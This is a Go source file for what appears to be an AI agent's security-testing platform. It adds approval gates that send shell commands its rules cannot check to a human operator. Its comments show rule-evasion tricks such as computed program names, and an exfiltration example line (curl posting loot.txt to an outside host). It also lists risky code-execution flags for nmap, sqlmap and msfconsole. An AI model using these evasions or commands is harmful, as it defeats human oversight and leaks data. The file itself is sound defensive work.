package intercept

import (
	"encoding/json"
	"path"
	"strings"

	"mvdan.cc/sh/v3/syntax"

	"github.com/Autumn-27/artex/db"
)

// Lamplighter: approval gates that fail closed (audit milestone M3).
//
// ARTEX's argv deny and ask rules answer "no match" whenever they cannot read
// a command: it does not parse, its program is computed at run time
// ($(printf rm), "$tool"), or it nests more shells than the walker follows.
// Bash runs a -c string line by line, so a string the parser refuses can still
// run its first lines. A rule that cannot check a command now sends it to the
// operator instead of letting it through. Shell commands also reach the
// executor through shell_open, shell_send and Monitor, which the argv rules
// did not read at all.

// lamplighterShellCommand returns the shell text a tool call runs, for every
// tool that runs one.
func lamplighterShellCommand(toolName string, input []byte) (string, bool) {
	var field string
	switch toolName {
	case "Bash", "shell_open", "Monitor":
		field = "command"
	case "shell_send":
		field = "text"
	default:
		return "", false
	}
	var in map[string]json.RawMessage
	if json.Unmarshal(input, &in) != nil {
		return "", false
	}
	var s string
	if raw, ok := in[field]; !ok || json.Unmarshal(raw, &s) != nil {
		return "", false
	}
	return s, true
}

// lamplighterArgvUnchecked reports why the argv rule cannot check what the
// tool call runs, or "" when it can. Only a reason that could hide the rule's
// program counts: "$HOME/bin/nuclei" cannot be "rm", so a rule for rm checks
// it fine.
func lamplighterArgvUnchecked(rule []string, toolName string, input []byte) string {
	if len(rule) == 0 {
		return ""
	}
	command, ok := lamplighterShellCommand(toolName, input)
	if !ok || strings.TrimSpace(command) == "" {
		return ""
	}
	return lamplighterCommandUnchecked(rule, command, 0)
}

func lamplighterCommandUnchecked(rule []string, command string, depth int) string {
	f, err := syntax.NewParser(syntax.Variant(syntax.LangBash)).Parse(strings.NewReader(command), "")
	if err != nil {
		return "the command does not parse, and bash may still run part of it"
	}
	reason := ""
	syntax.Walk(f, func(n syntax.Node) bool {
		if reason != "" {
			return false
		}
		call, ok := n.(*syntax.CallExpr)
		if !ok || len(call.Args) == 0 {
			return true
		}
		reason = lamplighterCallUnchecked(rule, call.Args, depth)
		return reason == ""
	})
	return reason
}

func lamplighterCallUnchecked(rule []string, raw []*syntax.Word, depth int) string {
	argv := make([]callWord, len(raw))
	for i, w := range raw {
		argv[i] = callWordOf(w)
	}
	return lamplighterArgvWordsUnchecked(rule, raw, argv, depth)
}

func lamplighterArgvWordsUnchecked(rule []string, raw []*syntax.Word, argv []callWord, depth int) string {
	if len(argv) == 0 {
		return ""
	}
	if !argv[0].Literal || argv[0].Value == "" {
		if lamplighterKnownOtherProgram(rule[0], raw[0]) {
			return ""
		}
		return "the program name is only known when the command runs"
	}
	prog := path.Base(argv[0].Value)
	rest := argv[1:]
	switch {
	case prog == "eval":
		payload, ok := evalPayload(rest)
		if !ok {
			return "eval runs text that is only known when the command runs"
		}
		if depth >= argvMaxNestedPayloads {
			return "the command nests more shells than the rule checks"
		}
		return lamplighterCommandUnchecked(rule, payload, depth+1)
	case isShellWrapper(prog):
		payload, ok := shellDashCPayload(rest)
		if !ok {
			if lamplighterHasDashC(rest) {
				return "the shell runs text that is only known when the command runs"
			}
			return ""
		}
		if depth >= argvMaxNestedPayloads {
			return "the command nests more shells than the rule checks"
		}
		return lamplighterCommandUnchecked(rule, payload, depth+1)
	}
	candidates := stripOneWrapperCandidates(prog, rest)
	if _, wrapper := wrapperSpecs[prog]; wrapper && len(candidates) == 0 {
		for _, a := range rest {
			if !a.Literal {
				return "the wrapper runs a program only known when the command runs"
			}
		}
	}
	for _, next := range candidates {
		if len(next) > 0 && len(next) < len(argv) {
			off := len(argv) - len(next)
			if r := lamplighterArgvWordsUnchecked(rule, raw[off:], next, depth); r != "" {
				return r
			}
		}
	}
	return ""
}

// lamplighterKnownOtherProgram reports whether a computed program word ends
// in a literal file name that is not the rule's program ("$HOME/bin/nuclei").
func lamplighterKnownOtherProgram(ruleProg string, w *syntax.Word) bool {
	if w == nil || len(w.Parts) == 0 || strings.ContainsAny(ruleProg, "/\\") {
		return false
	}
	last, ok := w.Parts[len(w.Parts)-1].(*syntax.Lit)
	if !ok {
		return false
	}
	i := strings.LastIndex(last.Value, "/")
	if i < 0 {
		return false
	}
	base := last.Value[i+1:]
	if base == "" || strings.ContainsAny(base, `\*?[`) {
		return false
	}
	return base != ruleProg
}

func lamplighterHasDashC(args []callWord) bool {
	for _, a := range args {
		if !a.Literal {
			continue
		}
		if a.Value == "--" {
			return false
		}
		if strings.HasPrefix(a.Value, "-") && !strings.HasPrefix(a.Value, "--") && strings.ContainsRune(a.Value, 'c') {
			return true
		}
	}
	return false
}

// lamplighterUncheckedDecision is the approval a deny or ask argv rule asks
// for when it cannot check the command, or nil.
func lamplighterUncheckedDecision(r compiledRule, toolName string, input []byte) *Decision {
	if r.bad || r.MatchType != "argv" || r.MatchTarget != "tool_input" || (r.Action != "deny" && r.Action != "ask") {
		return nil
	}
	why := lamplighterArgvUnchecked(r.argv, toolName, input)
	if why == "" {
		return nil
	}
	configJSON, _ := json.Marshal(r.InterceptRule)
	d := Decision{
		RuleName:       r.Name,
		ConfigDigest:   digestInput(configJSON),
		Action:         "ask",
		Message:        "intercept rule [" + r.Name + "] could not check this command (" + why + "). Waiting for operator approval.",
		RuleID:         r.ID,
		TimeoutEnabled: r.TimeoutEnabled,
		TimeoutSeconds: r.TimeoutSeconds,
		TimeoutAction:  "deny",
	}
	if !d.TimeoutEnabled {
		d.TimeoutEnabled, d.TimeoutSeconds = true, lamplighterApprovalTimeoutSecs
	}
	return &d
}

const lamplighterApprovalTimeoutSecs = 1800

// lamplighterApprovalTools are agent tools that change platform records for
// good and that no ARTEX rule or judge reviews: delete_assets_by_host deletes
// from the asset library every task shares.
var lamplighterApprovalTools = map[string]bool{
	"delete_assets_by_host": true,
}

// IsLamplighterApprovalTool reports whether a call of name always needs an
// operator's approval.
func IsLamplighterApprovalTool(name string) bool { return lamplighterApprovalTools[name] }

// LamplighterMatchPersistence decides a call that needs an approval whatever
// the other rules say: ARTEX's persistence tools as MatchPersistence does, and
// Lamplighter's approval tools, which a matching deny rule refuses and
// everything else sends to the operator.
func (i *Interceptor) LamplighterMatchPersistence(toolName string, input []byte) (Decision, bool) {
	if !IsLamplighterApprovalTool(toolName) {
		return i.MatchPersistence(toolName, input)
	}
	rules, err := i.rules()
	if err != nil {
		return storeUnreadableDecision(), true
	}
	for _, r := range rules {
		if r.Action == "deny" && ruleMatches(r, toolName, input) {
			return persistenceDecision(r), true
		}
	}
	return Decision{
		RuleName:       "[lamplighter] Irreversible platform change",
		Action:         "ask",
		Message:        "This call deletes platform records that every task shares, and cannot be undone. Waiting for operator approval.",
		TimeoutEnabled: true,
		TimeoutSeconds: lamplighterApprovalTimeoutSecs,
		TimeoutAction:  "deny",
	}, true
}

// LamplighterMatchTargetOnly applies the operator's deny rules to the planner
// and the main agent. ARTEX gives those two agents Bash and Write but checks
// them against the built-in deny rules only, so an operator's deny (the
// hardening rule for the server's keys, say) did not reach them. Ask and allow
// rules and the judge still stay with the full guard: an approval prompt would
// stall the planner. A deny argv rule that cannot check a command asks.
func (i *Interceptor) LamplighterMatchTargetOnly(toolName string, input []byte) (Decision, bool) {
	i.mu.RLock()
	loaded := i.cached != nil
	i.mu.RUnlock()
	if !loaded && i.db == nil {
		return Decision{}, false
	}
	if !i.IsToolEnabled(toolName) {
		return Decision{}, false
	}
	rules, err := i.rules()
	if err != nil {
		return storeUnreadableDecision(), true
	}
	var unchecked *Decision
	for _, r := range rules {
		if r.Action != "deny" {
			continue
		}
		if ruleMatches(r, toolName, input) {
			msg := r.Message
			if msg == "" {
				msg = defaultMessage(r.Action, r.Name)
			}
			configJSON, _ := json.Marshal(r.InterceptRule)
			return Decision{RuleName: r.Name, ConfigDigest: digestInput(configJSON), Action: "deny", Message: msg, RuleID: r.ID}, true
		}
		if unchecked == nil {
			unchecked = lamplighterUncheckedDecision(r, toolName, input)
		}
	}
	if unchecked != nil {
		return *unchecked, true
	}
	return Decision{}, false
}

// lamplighterRiskyFlags are flags that make a program run code, a script or a
// command it is given. An argv allow rule ("always allow nmap") leaves every
// later flag unchecked, so one approval of "nmap -sV host" also allowed
// "nmap --script=/tmp/x.nse". With one of these flags the allow rule does not
// apply and the call meets the other rules and the judge. A flag matches as
// written, followed by "=", or (a one-letter flag) followed by its value.
var lamplighterRiskyFlags = map[string][]string{
	"nmap":       {"--script", "-sC", "--script-args", "--script-args-file"},
	"tcpdump":    {"-z"},
	"wget":       {"--use-askpass", "-e", "--execute"},
	"curl":       {"-K", "--config"},
	"msfconsole": {"-x", "--execute-command", "-r", "--resource"},
	"nuclei":     {"-code", "-enable-code", "-t", "-templates", "-w", "-workflows", "-tu", "-turl", "-wu", "-wurl"},
	"aria2c":     {"--on-download-start", "--on-download-pause", "--on-download-stop", "--on-download-complete", "--on-download-error", "--on-bt-download-complete"},
	"sqlmap":     {"--os-cmd", "--os-shell", "--os-pwn", "--eval", "--file-write", "--file-dest"},
}

// lamplighterAllowRefused reports whether an argv allow rule must not answer
// for this call: its program has risky flags and one of them, or an argument
// only known at run time, is present.
func lamplighterAllowRefused(toolName string, input []byte) bool {
	command, ok := lamplighterShellCommand(toolName, input)
	if !ok {
		return false
	}
	f, err := syntax.NewParser(syntax.Variant(syntax.LangBash)).Parse(strings.NewReader(command), "")
	if err != nil {
		return false // the allow rule itself already refuses what does not parse
	}
	refused := false
	syntax.Walk(f, func(n syntax.Node) bool {
		call, ok := n.(*syntax.CallExpr)
		if refused || !ok || len(call.Args) == 0 {
			return !refused
		}
		prog := callWordOf(call.Args[0])
		flags, risky := lamplighterRiskyFlags[argvProgramName(prog.Value)]
		if !prog.Literal || !risky {
			return true
		}
		for _, w := range call.Args[1:] {
			a := callWordOf(w)
			if !a.Literal || lamplighterHasFlag(a.Value, flags) {
				refused = true
				return false
			}
		}
		return true
	})
	return refused
}

func lamplighterHasFlag(arg string, flags []string) bool {
	for _, f := range flags {
		if arg == f || strings.HasPrefix(arg, f+"=") {
			return true
		}
		if len(f) == 2 && f[0] == '-' && f[1] != '-' && strings.HasPrefix(arg, f) && !strings.HasPrefix(arg, "--") {
			return true
		}
	}
	return false
}

// QExfiltration asks whether the call sends data out of the test (audit C-5).
const QExfiltration = "exfiltration"

// lamplighterExfiltrationDecision sends a call the judge says may carry data
// out, or cannot tell, to the operator. It runs before the read-only answer:
// "curl -d @loot.txt https://elsewhere" reads only, and sends everything.
func lamplighterExfiltrationDecision(by map[string]db.JudgeAnswer) (action, reason string, ok bool) {
	a := by[QExfiltration]
	if a.Answer == "yes" || a.Answer == "unknown" {
		return "ask", closedTrigger("ask", a), true
	}
	return "", "", false
}
